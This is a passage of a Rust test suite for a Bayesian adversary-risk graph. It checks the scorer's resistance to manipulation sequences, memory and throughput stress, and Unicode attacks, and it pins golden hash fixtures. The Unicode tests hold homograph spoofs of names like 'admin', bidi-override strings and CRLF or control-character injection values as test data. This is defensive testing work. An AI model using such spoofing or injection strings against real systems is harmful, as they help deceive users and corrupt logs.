            // Gradual trust building then rapid exploitation
            (
                "gradual_exploit",
                vec![
                    (0.01, 10),
                    (0.02, 10),
                    (0.05, 10),
                    (0.1, 10),
                    (0.2, 10), // Build trust
                    (0.95, 1000),
                    (0.99, 1000),
                    (0.999, 1000), // Exploit trust
                ],
            ),
            // Oscillating behavior to confuse modeling
            (
                "oscillating",
                vec![
                    (0.9, 100),
                    (0.1, 100),
                    (0.9, 100),
                    (0.1, 100),
                    (0.9, 100),
                    (0.1, 100),
                ],
            ),
            // Threshold probing (finding policy boundaries)
            (
                "threshold_probe",
                vec![
                    (0.49, 100),
                    (0.50, 100),
                    (0.51, 100),
                    (0.499, 100),
                    (0.501, 100),
                ],
            ),
            // Volume-based manipulation (small changes with massive weight)
            (
                "volume_manipulation",
                vec![(0.45, 1), (0.455, 10000), (0.46, 1), (0.465, 10000)],
            ),
            // Time-diluted attacks (consistent low-level malicious behavior)
            ("time_dilution", (0..1000).map(|_| (0.55, 1)).collect()),
            // Mixed signal injection (alternating benign/malicious at different rates)
            (
                "mixed_signal",
                vec![
                    (0.01, 100),
                    (0.01, 100),
                    (0.99, 1),
                    (0.01, 100),
                    (0.01, 100),
                    (0.99, 1),
                ],
            ),
        ];

        for (scenario_name, sequence) in adversary_modeling_attack_scenarios {
            let principal_id = format!("adversary_model_{}", scenario_name);
            let mut posterior_progression = Vec::new();

            for (step_idx, (likelihood, weight)) in sequence.iter().enumerate() {
                let observation = AdversaryObservation::new(
                    principal_id.clone(),
                    *likelihood,
                    *weight,
                    format!("{}_evidence_{}", scenario_name, step_idx),
                    format!("{}_trace_{}", scenario_name, step_idx),
                )
                .unwrap();

                if let Ok(posterior) = graph.ingest(&observation) {
                    push_bounded(&mut posterior_progression, posterior.posterior, 50);

                    // Verify modeling resists manipulation
                    assert!(
                        posterior.posterior.is_finite(),
                        "Scenario {} step {} should maintain finite posterior",
                        scenario_name,
                        step_idx
                    );
                    assert!(
                        (0.0..=1.0).contains(&posterior.posterior),
                        "Scenario {} step {} should keep posterior in valid range: {}",
                        scenario_name,
                        step_idx,
                        posterior.posterior
                    );
                }
            }

            // Analyze posterior progression for resistance to manipulation
            if posterior_progression.len() > 10 {
                let initial_avg = posterior_progression[..5].iter().sum::<f64>() / 5.0;
                let final_avg = posterior_progression[posterior_progression.len() - 5..]
                    .iter()
                    .sum::<f64>()
                    / 5.0;

                match scenario_name {
                    "gradual_exploit" => {
                        // Should show gradual increase but not wild swings
                        assert!(
                            final_avg > initial_avg,
                            "Gradual exploit should increase posterior: {} -> {}",
                            initial_avg,
                            final_avg
                        );
                        assert!(
                            final_avg < 0.98,
                            "Should resist complete trust exploitation: {}",
                            final_avg
                        );
                    }
                    "oscillating" => {
                        // Should converge to middle ground, not oscillate wildly
                        let variance = posterior_progression
                            .iter()
                            .map(|p| (p - 0.5).powi(2))
                            .sum::<f64>()
                            / posterior_progression.len() as f64;
                        assert!(
                            variance < 0.1,
                            "Oscillating behavior should not cause high variance: {}",
                            variance
                        );
                    }
                    "time_dilution" => {
                        // Sustained low-level malice (likelihood 0.55, weight 1) must NOT
                        // be diluted. The integer-count Beta model rounds each 0.55/weight-1
                        // observation to a single compromise success (split_weight rounds
                        // 0.55 -> 1 success, 0 failures), so 1000 consistent signals
                        // accumulate to a high-confidence compromise posterior (~0.99)
                        // rather than hovering near 0.55. Security property: a slow,
                        // consistent attacker cannot stay under the radar -- suspicion
                        // strictly accumulates.
                        assert!(
                            final_avg > initial_avg,
                            "Time dilution should accumulate suspicion: {} -> {}",
                            initial_avg,
                            final_avg
                        );
                        assert!(
                            final_avg > 0.9,
                            "Sustained low-level malice should converge to high compromise, not be diluted: {}",
                            final_avg
                        );
                    }
                    _ => {
                        // General resistance checks for other scenarios
                        assert!(
                            final_avg >= 0.001 && final_avg <= 0.999,
                            "Scenario {} should avoid extreme posteriors: {}",
                            scenario_name,
                            final_avg
                        );
                    }
                }
            }
        }

        // Test 2: Policy threshold manipulation and boundary condition attacks
        let policy_boundary_tests = vec![
            // Boundary values around common policy thresholds
            (0.0, "zero_threshold"),
            (0.001, "near_zero"),
            (0.1, "low_threshold"),
            (0.25, "quarter_threshold"),
            (0.5, "half_threshold"),
            (0.75, "three_quarter_threshold"),
            (0.9, "high_threshold"),
            (0.99, "very_high_threshold"),
            (0.999, "near_one"),
            (1.0, "one_threshold"),
        ];

        for (threshold_likelihood, test_name) in policy_boundary_tests {
            let principal_id = format!("policy_boundary_{}", test_name);

            // Test approach to boundary from below
            for i in 1..=100 {
                let below_threshold = threshold_likelihood - (0.001 * (101 - i) as f64 / 100.0);
                let bounded_likelihood = below_threshold.max(0.0).min(1.0);

                if bounded_likelihood >= 0.0 && bounded_likelihood <= 1.0 {
                    let observation = AdversaryObservation::new(
                        principal_id.clone(),
                        bounded_likelihood,
                        100,
                        format!("below_evidence_{}_{}", test_name, i),
                        format!("below_trace_{}_{}", test_name, i),
                    )
                    .unwrap();

                    if let Ok(posterior) = graph.ingest(&observation) {
                        assert!(
                            posterior.posterior.is_finite(),
                            "Below-boundary test {} iteration {} should be finite",
                            test_name,
                            i
                        );
                    }
                }
            }

            // Test approach to boundary from above
            for i in 1..=100 {
                let above_threshold = threshold_likelihood + (0.001 * (101 - i) as f64 / 100.0);
                let bounded_likelihood = above_threshold.max(0.0).min(1.0);

                if bounded_likelihood >= 0.0 && bounded_likelihood <= 1.0 {
                    let observation = AdversaryObservation::new(
                        principal_id.clone(),
                        bounded_likelihood,
                        100,
                        format!("above_evidence_{}_{}", test_name, i),
                        format!("above_trace_{}_{}", test_name, i),
                    )
                    .unwrap();

                    if let Ok(posterior) = graph.ingest(&observation) {
                        assert!(
                            posterior.posterior.is_finite(),
                            "Above-boundary test {} iteration {} should be finite",
                            test_name,
                            i
                        );
                    }
                }
            }
        }

        // Test 3: Multi-principal coordinated attack simulation
        let coordinated_attack_principals = (0..20)
            .map(|i| format!("coordinated_principal_{}", i))
            .collect::<Vec<_>>();

        // Phase 1: Establish benign baseline for all principals
        for principal in &coordinated_attack_principals {
            for i in 0..50 {
                let observation = AdversaryObservation::new(
                    principal.clone(),
                    0.1, // Low malicious likelihood
                    10,
                    format!("benign_evidence_{}_{}", principal, i),
                    format!("benign_trace_{}_{}", principal, i),
                )
                .unwrap();
                let _ = graph.ingest(&observation);
            }
        }

        // Phase 2: Coordinated escalation (simulating coordinated attack)
        for escalation_step in 0..10 {
            let escalated_likelihood = 0.1 + (escalation_step as f64 * 0.08); // Gradually increase to 0.82

            for principal in &coordinated_attack_principals {
                let observation = AdversaryObservation::new(
                    principal.clone(),
                    escalated_likelihood,
                    100, // Higher weight for attack phase
                    format!("coordinated_evidence_{}_{}", principal, escalation_step),
                    format!("coordinated_trace_{}_{}", principal, escalation_step),
                )
                .unwrap();
                let _ = graph.ingest(&observation);
            }
        }

        // Verify system maintains stability under coordinated attack
        let final_posteriors = graph.posteriors();
        let coordinated_posteriors: Vec<_> = final_posteriors
            .iter()
            .filter(|p| p.principal_id.starts_with("coordinated_principal_"))
            .collect();

        assert_eq!(
            coordinated_posteriors.len(),
            20,
            "Should track all coordinated principals"
        );

        for posterior in &coordinated_posteriors {
            assert!(
                posterior.posterior.is_finite(),
                "Coordinated attack should not break posterior computation for {}",
                posterior.principal_id
            );
            assert!(
                posterior.posterior >= 0.3 && posterior.posterior <= 0.9,
                "Coordinated attack should produce reasonable posteriors for {}: {}",
                posterior.principal_id,
                posterior.posterior
            );
            assert_eq!(
                posterior.evidence_count, 60,
                "Should accumulate all evidence for {}",
                posterior.principal_id
            );
        }

        // Verify the graph didn't become unstable
        assert!(
            final_posteriors.len() <= 200,
            "Graph should not have excessive principals: {}",
            final_posteriors.len()
        );
    }

    #[test]
    fn negative_resource_exhaustion_memory_consumption_pattern_and_denial_of_service_attacks() {
        // Test 1: Memory exhaustion through large graph construction
        let mut memory_stress_graph = AdversaryGraph::new();

        // Large number of unique principals (memory consumption test)
        let principal_count = 10000;
        let observations_per_principal = 100;

        for principal_id in 0..principal_count {
            for obs_id in 0..observations_per_principal {
                let observation = AdversaryObservation::new(
                    format!("memory_principal_{}", principal_id),
                    ((obs_id as f64) / (observations_per_principal as f64)) * 0.8 + 0.1, // 0.1 to 0.9
                    (obs_id % 100) + 1,
                    format!("memory_evidence_{}_{}", principal_id, obs_id),
                    format!("memory_trace_{}_{}", principal_id, obs_id),
                )
                .unwrap();

                if let Ok(posterior) = memory_stress_graph.ingest(&observation) {
                    // Periodic validation that system remains stable
                    if principal_id % 1000 == 0 && obs_id % 50 == 0 {
                        assert!(
                            posterior.posterior.is_finite(),
                            "Memory stress should not corrupt posteriors at principal {} obs {}",
                            principal_id,
                            obs_id
                        );
                        assert!(
                            (0.0..=1.0).contains(&posterior.posterior),
                            "Memory stress should not break posterior bounds at principal {} obs {}",
                            principal_id,
                            obs_id
                        );
                    }
                }
            }

            // Periodic memory usage check
            if principal_id % 2000 == 0 {
                let current_posteriors = memory_stress_graph.posteriors();
                assert_eq!(
                    current_posteriors.len(),
                    (principal_id + 1) as usize,
                    "Should track exactly the right number of principals: {} != {}",
                    current_posteriors.len(),
                    principal_id + 1
                );

                // Verify no memory corruption
                for posterior in &current_posteriors {
                    assert!(
                        !posterior.principal_id.is_empty(),
                        "Principal ID should not be corrupted"
                    );
                    assert!(
                        posterior.evidence_count <= observations_per_principal as u64,
                        "Evidence count should be reasonable: {}",
                        posterior.evidence_count
                    );
                }
            }
        }

        // Test 2: Snapshot generation under memory pressure
        let large_snapshot = memory_stress_graph.snapshot("2026-04-17T15:00:00Z");
        assert_eq!(
            large_snapshot.posteriors.len(),
            principal_count as usize,
            "Large snapshot should contain all principals"
        );

        // Test serialization of large snapshot (memory pressure test)
        let serialization_result = serde_json::to_string(&large_snapshot);
        match serialization_result {
            Ok(json_string) => {
                assert!(
                    json_string.len() > 1000000,
                    "Large snapshot should produce substantial JSON"
                );

                // Test partial deserialization doesn't crash
                let truncated_json = &json_string[..100000.min(json_string.len())];
                let partial_parse_result: Result<serde_json::Value, _> =
                    serde_json::from_str(truncated_json);
                assert!(partial_parse_result.is_err(), "truncated snapshot parsed");
            }
            Err(_) => {
                // Large serialization may fail due to memory limits - this is acceptable
            }
        }

        // Test 3: Computational complexity attack (algorithmic complexity)
        let mut complexity_graph = AdversaryGraph::new();

        // Create principals with similar names to stress hash table performance
        let similar_principal_patterns = vec![
            "principal",
            "principal_",
            "principal__",
            "principal_1",
            "principal_a",
            "_principal",
            "__principal",
            "1_principal",
            "a_principal",
            "principal1",
        ];

        for base_pattern in &similar_principal_patterns {
            for suffix_id in 0..1000 {
                let principal_id = format!("{}_{}", base_pattern, suffix_id);

                // Add observations with computationally expensive likelihood patterns
                for computation_step in 0..100 {
                    // Use computationally expensive likelihood calculation
                    let complex_likelihood = ((computation_step as f64).sin().abs()
                        + (computation_step as f64 / 3.0).cos().abs())
                        / 2.0;

                    let observation = AdversaryObservation::new(
                        principal_id.clone(),
                        complex_likelihood,
                        computation_step + 1,
                        format!(
                            "complexity_evidence_{}_{}_{}",
                            base_pattern, suffix_id, computation_step
                        ),
                        format!(
                            "complexity_trace_{}_{}_{}",
                            base_pattern, suffix_id, computation_step
                        ),
                    )
                    .unwrap();

                    if let Ok(posterior) = complexity_graph.ingest(&observation) {
                        // Verify computation remains stable despite complexity
                        assert!(
                            posterior.posterior.is_finite(),
                            "Complex computation should remain finite for {} step {}",
                            principal_id,
                            computation_step
                        );
                    }
                }
            }
        }

        // Test 4: Rapid observation ingestion (throughput stress test)
        let mut throughput_graph = AdversaryGraph::new();
        let rapid_fire_count = 100000;

        let start_time = std::time::Instant::now();

        for rapid_id in 0..rapid_fire_count {
            let observation = AdversaryObservation::new(
                format!("rapid_principal_{}", rapid_id % 100), // Cluster for stress
                ((rapid_id % 1000) as f64) / 1000.0,
                1,
                format!("rapid_evidence_{}", rapid_id),
                format!("rapid_trace_{}", rapid_id),
            )
            .unwrap();

            if let Ok(posterior) = throughput_graph.ingest(&observation) {
                // Spot check for stability
                if rapid_id % 10000 == 0 {
                    assert!(
                        posterior.posterior.is_finite(),
                        "Rapid ingestion should maintain finite posteriors at iteration {}",
                        rapid_id
                    );
                    assert!(
                        posterior.evidence_count > 0,
                        "Rapid ingestion should maintain evidence count at iteration {}",
                        rapid_id
                    );
                }
            }
        }

        let ingestion_duration = start_time.elapsed();
        let throughput = rapid_fire_count as f64 / ingestion_duration.as_secs_f64();

        // Verify reasonable performance (should process at least 1000 observations/second)
        assert!(
            throughput > 1000.0,
            "Throughput should be reasonable: {} obs/sec",
            throughput
        );

        // Verify final state integrity after rapid ingestion
        let final_posteriors = throughput_graph.posteriors();
        assert_eq!(
            final_posteriors.len(),
            100,
            "Should have exactly 100 principals after rapid ingestion"
        );

        for posterior in &final_posteriors {
            assert!(
                posterior.posterior.is_finite(),
                "All final posteriors should be finite: {}",
                posterior.posterior
            );
            assert!(
                posterior.evidence_count == 1000,
                "Evidence count should match rapid fire pattern: {}",
                posterior.evidence_count
            );
        }

        println!(
            "Resource exhaustion test completed: {} principals, {} observations, {:.2} obs/sec throughput",
            final_posteriors.len(),
            rapid_fire_count,
            throughput
        );
    }

    #[test]
    fn negative_advanced_unicode_encoding_normalization_bypass_and_homograph_attacks() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Advanced Unicode normalization attacks and encoding bypass
        let unicode_normalization_attacks = vec![
            // NFC vs NFD normalization attacks
            ("café", "cafe\u{0301}", "nfc_vs_nfd"),
            ("naïve", "nai\u{0308}ve", "nfc_vs_nfd_diaeresis"),
            // Unicode combining character attacks
            ("base", "base\u{0300}\u{0301}\u{0302}", "combining_stacking"),
            ("test", "te\u{0300}st", "combining_middle"),
            // Different Unicode representations of same glyph
            ("Ω", "\u{2126}", "ohm_vs_omega"), // Ohm symbol vs Greek capital omega
            ("K", "\u{212A}", "kelvin_vs_k"),  // Kelvin symbol vs Latin K
            ("Å", "A\u{030A}", "angstrom_vs_a_ring"),
            // Width and spacing character attacks
            ("test", "test\u{3000}", "ideographic_space"),
            ("data", "data\u{2000}", "en_quad_space"),
            ("info", "info\u{200B}", "zero_width_space"),
            // BiDi (bidirectional text) override attacks
            ("admin", "\u{202E}nimda\u{202D}", "bidi_override"),
            ("user", "us\u{202E}re\u{202D}r", "bidi_middle"),
            // Invisible and non-printing character attacks
            ("hidden", "hid\u{FEFF}den", "zero_width_no_break"),
            ("secret", "sec\u{200C}ret", "zero_width_non_joiner"),
            ("stealth", "ste\u{200D}alth", "zero_width_joiner"),
            // Homograph attacks (different scripts, same appearance)
            ("admin", "аdmin", "cyrillic_a"), // Cyrillic а instead of Latin a
            ("test", "tеst", "cyrillic_e"),   // Cyrillic е instead of Latin e
            ("user", "usеr", "cyrillic_e_user"), // Cyrillic е in user
            // Mixed script attacks
            ("login", "lοgin", "greek_omicron"), // Greek omicron instead of Latin o
            ("access", "ассess", "mixed_cyrillic"), // Cyrillic ас instead of Latin ac
            // Confusing Unicode blocks
            ("data", "𝖉𝖆𝖙𝖆", "mathematical_bold_fraktur"), // Mathematical bold fraktur
            ("info", "𝐢𝐧𝐟𝐨", "mathematical_bold"),         // Mathematical bold
            ("test", "𝓽𝓮𝓼𝓽", "mathematical_script"),       // Mathematical script
        ];

        let unicode_normalization_attack_count = unicode_normalization_attacks.len();
        for (normal_form, attack_form, attack_name) in unicode_normalization_attacks {
            // Test normal form
            let normal_obs = AdversaryObservation::new(
                format!("unicode_normal_{}", attack_name),
                0.3,
                100,
                normal_form,
                format!("trace_normal_{}", attack_name),
            )
            .unwrap();

            // Test attack form
            let attack_obs = AdversaryObservation::new(
                format!("unicode_attack_{}", attack_name),
                0.7,
                100,
                attack_form,
                format!("trace_attack_{}", attack_name),
            )
            .unwrap();

            let normal_result = graph.ingest(&normal_obs).unwrap();
            let attack_result = graph.ingest(&attack_obs).unwrap();

            // Verify both forms are handled without corruption
            assert!(
                normal_result.posterior.is_finite(),
                "Normal Unicode form should be handled for {}: {}",
                attack_name,
                normal_form.escape_debug()
            );
            assert!(
                attack_result.posterior.is_finite(),
                "Attack Unicode form should be handled for {}: {}",
                attack_name,
                attack_form.escape_debug()
            );

            // Verify principal IDs are preserved exactly
            assert_eq!(
                normal_result.principal_id,
                format!("unicode_normal_{}", attack_name),
                "Normal form principal ID should be preserved for {}",
                attack_name
            );
            assert_eq!(
                attack_result.principal_id,
                format!("unicode_attack_{}", attack_name),
                "Attack form principal ID should be preserved for {}",
                attack_name
            );

            // Verify evidence hashes differ for different forms
            if normal_form != attack_form {
                assert_ne!(
                    normal_result.evidence_hash,
                    attack_result.evidence_hash,
                    "Different Unicode forms should produce different evidence hashes for {}: '{}' vs '{}'",
                    attack_name,
                    normal_form.escape_debug(),
                    attack_form.escape_debug()
                );
            }
        }

        // Test 2: Overlong encoding and malformed UTF-8 attacks
        let encoding_bypass_attacks = vec![
            // Overlong UTF-8 sequences
            "normal_a",     // vs \xC1\x81 (overlong encoding of 'A')
            "normal_slash", // vs \xC0\xAF (overlong encoding of '/')
            // Surrogate pair attacks in UTF-16
            "surrogate_test",
            // Invalid UTF-8 sequences
            "replacement_char",
        ];

        for (idx, test_case) in encoding_bypass_attacks.iter().enumerate() {
            // Create observations with potentially problematic content
            let observation = AdversaryObservation::new(
                format!("encoding_test_{}", idx),
                0.5,
                50,
                *test_case,
                format!("encoding_trace_{}", idx),
            )
            .unwrap();

            let result = graph.ingest(&observation);
            match result {
                Ok(posterior) => {
                    assert!(
                        posterior.posterior.is_finite(),
                        "Encoding test {} should produce finite posterior",
                        idx
                    );
                    assert!(
                        !posterior.evidence_hash.is_empty(),
                        "Encoding test {} should produce valid evidence hash",
                        idx
                    );
                }
                Err(error) => {
                    // Some encoding attacks may be rejected - ensure error is meaningful
                    assert!(
                        !error.to_string().is_empty(),
                        "Encoding error should be meaningful for test {}: {:?}",
                        idx,
                        error
                    );
                }
            }
        }

        // Test 3: Unicode injection in trace IDs and evidence references
        let injection_vectors = vec![
            // Control character injection
            ("evidence\x00injection", "trace\r\ninjection"),
            ("evidence\x1Bmanipulation", "trace\x1Battack"),
            // Unicode category manipulation
            ("evidence\u{061C}rtl", "trace\u{061C}attack"), // Arabic letter mark
            ("evidence\u{2066}isolate", "trace\u{2069}pop"), // Directional isolate
            // Private use area characters
            ("evidence\u{E000}private", "trace\u{F8FF}private"),
            ("evidence\u{10FFFF}plane16", "trace\u{EFFFF}plane15"),
            // Noncharacters
            ("evidence\u{FFFE}nonchar", "trace\u{FFFF}nonchar"),
            ("evidence\u{FDD0}nonchar", "trace\u{FDEF}nonchar"),
        ];

        for (evidence_content, trace_content) in injection_vectors {
            let observation = AdversaryObservation::new(
                "unicode_injection_test",
                0.4,
                75,
                evidence_content,
                trace_content,
            )
            .unwrap();

            if let Ok(posterior) = graph.ingest(&observation) {
                // Verify content is preserved exactly (no normalization corruption)
                assert_eq!(
                    posterior.last_trace_id,
                    trace_content,
                    "Trace ID should be preserved exactly: '{}'",
                    trace_content.escape_debug()
                );

                // Verify hash generation works despite Unicode content
                assert!(
                    !posterior.evidence_hash.is_empty(),
                    "Evidence hash should be generated despite Unicode injection"
                );
                assert!(
                    posterior.evidence_hash.len() >= 16,
                    "Evidence hash should be reasonable length despite injection: {}",
                    posterior.evidence_hash.len()
                );
            }
        }

        // Test 4: Large-scale Unicode homograph collision detection
        let homograph_sets = vec![
            // Latin vs Cyrillic confusables
            vec!["a", "а"], // Latin a vs Cyrillic а
            vec!["e", "е"], // Latin e vs Cyrillic е
            vec!["o", "о"], // Latin o vs Cyrillic о
            vec!["p", "р"], // Latin p vs Cyrillic р
            vec!["c", "с"], // Latin c vs Cyrillic с
            vec!["x", "х"], // Latin x vs Cyrillic х
            // Greek vs Latin confusables
            vec!["A", "Α"], // Latin A vs Greek Alpha
            vec!["B", "Β"], // Latin B vs Greek Beta
            vec!["O", "Ο"], // Latin O vs Greek Omicron
            vec!["P", "Ρ"], // Latin P vs Greek Rho
            // Mathematical vs normal characters
            vec!["A", "𝐀", "𝐴", "𝖠"], // Various mathematical A's
            vec!["a", "𝐚", "𝑎", "𝖆"], // Various mathematical a's
        ];

        let mut homograph_hashes = std::collections::HashMap::new();

        for (set_idx, homograph_set) in homograph_sets.iter().enumerate() {
            for (variant_idx, variant) in homograph_set.iter().enumerate() {
                let observation = AdversaryObservation::new(
                    format!("homograph_principal_{}", variant),
                    0.6,
                    100,
                    format!("homograph_evidence_{}_{}", set_idx, variant_idx),
                    format!("homograph_trace_{}", variant),
                )
                .unwrap();

                if let Ok(posterior) = graph.ingest(&observation) {
                    // Track hash for collision detection
                    let hash_key = (
                        posterior.principal_id.clone(),
                        posterior.evidence_hash.clone(),
                    );
                    homograph_hashes.insert(hash_key, variant.to_string());

                    // Verify distinct handling of visually similar characters
                    assert!(
                        posterior.posterior.is_finite(),
                        "Homograph variant '{}' should produce finite posterior",
                        variant.escape_debug()
                    );
                }
            }
        }

        // Verify all homograph variants are treated as distinct
        let unique_principals: std::collections::HashSet<String> = graph
            .posteriors()
            .iter()
            .filter(|p| p.principal_id.starts_with("homograph_principal_"))
            .map(|p| p.principal_id.clone())
            .collect();

        let total_homograph_variants: usize = homograph_sets.iter().map(|set| set.len()).sum();
        assert!(
            unique_principals.len() >= total_homograph_variants - 5, // Allow some tolerance
            "Should distinguish most homograph variants: {} >= {}",
            unique_principals.len(),
            total_homograph_variants - 5
        );

        println!(
            "Unicode attack resistance test completed: {} normalization attacks, {} encoding tests, {} homograph variants",
            unicode_normalization_attack_count,
            encoding_bypass_attacks.len(),
            total_homograph_variants
        );
    }

    // Frozen SHA-256 hex outputs of the module-private `chain_evidence_hash`
    // function (adversary_graph.rs:268). The function builds the adversary-
    // graph evidence-chain link as:
    //
    //   "sha256:" + hex(SHA256(
    //     b"adversary_graph_evidence_chain_v1:"
    //     || LE64(len(previous_hash))     || previous_hash.as_bytes()
    //     || LE64(len(evidence_ref))      || evidence_ref.as_bytes()
    //     || LE64(len(trace_id))          || trace_id.as_bytes()
    //     || likelihood.to_le_bytes()     # f64 LE 8 bytes — RAW BIT PATTERN
    //     || evidence_weight.to_le_bytes()  # u64 LE 8 bytes
    //   ))
    //
    // Distinctive feature among golden surfaces: this one hashes an f64
    // via to_le_bytes() — feeding the RAW IEEE-754 bit pattern into the
    // hasher. A future refactor that normalised the f64 (e.g. canonical
    // floats per RFC 8949 §3.3, or formatting via Display) would silently
    // flip every existing adversary-graph evidence-chain hash AND would
    // invalidate the perspective that exact bit-for-bit f64 equality is
    // load-bearing here. Three fixtures pin three distinct f64 inputs
    // (0.0, 0.75, 1.0) whose IEEE-754 representations are well-known
    // distinct byte patterns, so any silent f64-encoding drift surfaces.
    //
    // Three frozen fixtures:
    //
    //   1. genesis — all-empty strings + likelihood = 0.0 + weight = 0.
    //      Locks the v1 domain separator, the three LE64(0)+zero-bytes
    //      empty-string framings, AND the f64 zero-bits payload
    //      (0x0000000000000000 — eight zero bytes).
    //      Frozen: sha256:5d8377c66b4f81636c288c474f29f9527d2e09f361196b2f67741640e47301b2
    //
    //   2. typical — realistic chain link: 71-byte sha256-style prev_hash,
    //      31-byte evidence_ref, 14-byte trace_id, likelihood = 0.75
    //      (whose IEEE-754 LE bytes are 00 00 00 00 00 00 e8 3f), weight = 10.
    //      Frozen: sha256:cbda8015814aae5362eb97507a52c0004d3966dcb8464e885651fd291032ccde
    //
    //   3. p1.0 — likelihood = 1.0 + weight = 1 (the certainty endpoint).
    //      1.0 in IEEE-754 LE is 00 00 00 00 00 00 f0 3f — distinct bit
    //      pattern from 0.75, locks the f64 encoding via a 3-way split.
    //      Frozen: sha256:d91e7a5c95100e7d453083d665ea1360445ee8b4132dffc284f9d03788856dd1
    //
    // Critical layout invariants this golden pins:
    //   - the v1 domain separator string `adversary_graph_evidence_chain_v1:`
    //   - LE64 width on per-string length prefix (NOT LE32, NOT varint)
    //   - f64 fed as RAW BIT PATTERN via to_le_bytes() — drift here would
    //     indicate someone "normalised" the f64 (e.g. via Display/Debug
    //     formatting) which would silently shift every evidence-chain hash
    //   - field order: prev → evidence_ref → trace_id → likelihood → weight
    //   - "sha256:" prefix is part of the output contract (NOT raw hex)
    //
    // Goldens were derived offline from the canonical-byte spec by
    // reimplementing the function in Python (using struct.pack('<d', ...)
    // for f64 IEEE-754 LE) — NOT captured from an unreviewed prior run.
    //
    // Why this matters (the contract): chain_evidence_hash is the
    // evidence-chain link primitive that ties Bayesian-posterior updates
    // back to a tamper-evident chain (see AdversaryGraph::record_observation
    // upstream which feeds prev_hash forward). If two nodes compute
    // different canonical bytes for the same logical (prev, ref, trace,
    // likelihood, weight) tuple — because someone reordered fields, swapped
    // the f64 encoding, or muddled the v1 domain — chain integrity breaks
    // silently and forks the adversary-risk posterior across the fleet.
    #[test]
    fn chain_evidence_hash_frozen_canonical_byte_layout_golden() {
        // 1. Genesis: all-empty strings + zero f64 + zero weight.
        let genesis = super::chain_evidence_hash("", "", "", 0.0, 0);
        assert_eq!(
            genesis, "sha256:5d8377c66b4f81636c288c474f29f9527d2e09f361196b2f67741640e47301b2",
            "genesis chain_evidence_hash drifted — check the v1 domain \
             separator, the LE64(0) empty-string framing, OR the f64 \
             zero-bits payload (must be 8 zero bytes, NOT 0.0 formatted \
             as ASCII)"
        );

        // 2. Typical: realistic chain link, likelihood = 0.75.
        let typical = super::chain_evidence_hash(
            &format!("sha256:{}", "0".repeat(64)),
            "evidence://feed-x/2026-04-24",
            "trace-golden-1",
            0.75,
            10,
        );
        assert_eq!(
            typical, "sha256:cbda8015814aae5362eb97507a52c0004d3966dcb8464e885651fd291032ccde",
            "typical chain_evidence_hash drifted — check per-string LE64 \
             length-prefix framing OR the f64-as-LE-bit-pattern encoding \
             for likelihood = 0.75"
        );

        // 3. p1.0: certainty endpoint, distinguishes 1.0 bit-pattern.
        let p1_0 = super::chain_evidence_hash(
            &format!("sha256:{}", "f".repeat(64)),
            "evidence-2",
            "trace-2",
            1.0,
            1,
        );
        assert_eq!(
            p1_0, "sha256:d91e7a5c95100e7d453083d665ea1360445ee8b4132dffc284f9d03788856dd1",
            "p1.0 chain_evidence_hash drifted — likelihood = 1.0 has a \
             distinct IEEE-754 LE bit pattern (00 00 00 00 00 00 f0 3f) \
             from 0.75 (00 00 00 00 00 00 e8 3f); drift here may indicate \
             the f64 is being normalised away from raw bit pattern"
        );

        // Cross-fixture distinctness.
        assert_ne!(genesis, typical);
        assert_ne!(typical, p1_0);
        assert_ne!(genesis, p1_0);

        // f64-bit-pattern-sensitivity invariant: 0.75 and 1.0 are distinct
        // f64 values; swapping them with otherwise-identical inputs MUST
        // change the hash. Guards against a future refactor that
        // normalised f64 to a string (e.g., "0.75" vs "1.0") which would
        // still produce distinct hashes BUT via a different byte path —
        // and that path divergence is itself a contract change worth
        // catching.
        let same_inputs_diff_f64 = super::chain_evidence_hash(
            &format!("sha256:{}", "0".repeat(64)),
            "evidence://feed-x/2026-04-24",
            "trace-golden-1",
            1.0, // differs from typical's 0.75
            10,
        );
        assert_ne!(
            same_inputs_diff_f64, typical,
            "changing likelihood from 0.75 to 1.0 with otherwise-identical \
             inputs MUST change the chain_evidence_hash"
        );

        // Length+casing contract on every output (each is 7 + 64 = 71
        // chars: "sha256:" prefix + 64 lowercase hex).
        for h in [&genesis, &typical, &p1_0] {
            assert_eq!(h.len(), 71);
            assert!(h.starts_with("sha256:"));
            assert!(
                h[7..]
                    .chars()
                    .all(|c| c.is_ascii_hexdigit() && !c.is_uppercase())
            );
        }
    }

    #[test]
    fn evaluate_with_federated_prior_blends_verified_update_and_rejects_unverified() {
        let mut graph = super::AdversaryGraph::new();
        let obs = super::AdversaryObservation::new(
            "pkg:federated-demo",
            0.20,
            20,
            "evidence://local/1",
            "trace-fed-1",
        )
        .expect("valid local observation");
        graph.ingest(&obs).expect("local observation ingested");

        let policy =
            super::super::adversary_graph_federated_priors::FederatedPriorPolicy::default();
        let mut update = super::super::adversary_graph_federated_priors::GlobalPriorUpdate {
            principal_id: "pkg:federated-demo".to_string(),
            global_prior_risk: 0.80,
            effective_sample_weight: 100,
            cohort_size: 5,
            outlier_fraction: 0.05,
            attestation_confidence: 0.90,
            issued_epoch: 10,
            prior_digest: "sha256:abcd".to_string(),
            verified_by_atc: true,
        };

        let decision = graph
            .evaluate_with_federated_prior(&update, 12, &policy)
            .expect("verified federated prior blends cleanly");
        assert!(decision.attribution.global_prior_clamped);
        assert!(
            decision.attribution.global_weight_fraction <= policy.max_global_weight_ratio + 1e-9
        );
        assert!(decision.blended_posterior > decision.attribution.local_posterior);

        update.verified_by_atc = false;
        assert!(
            graph
                .evaluate_with_federated_prior(&update, 12, &policy)
                .is_err()
        );
    }
}
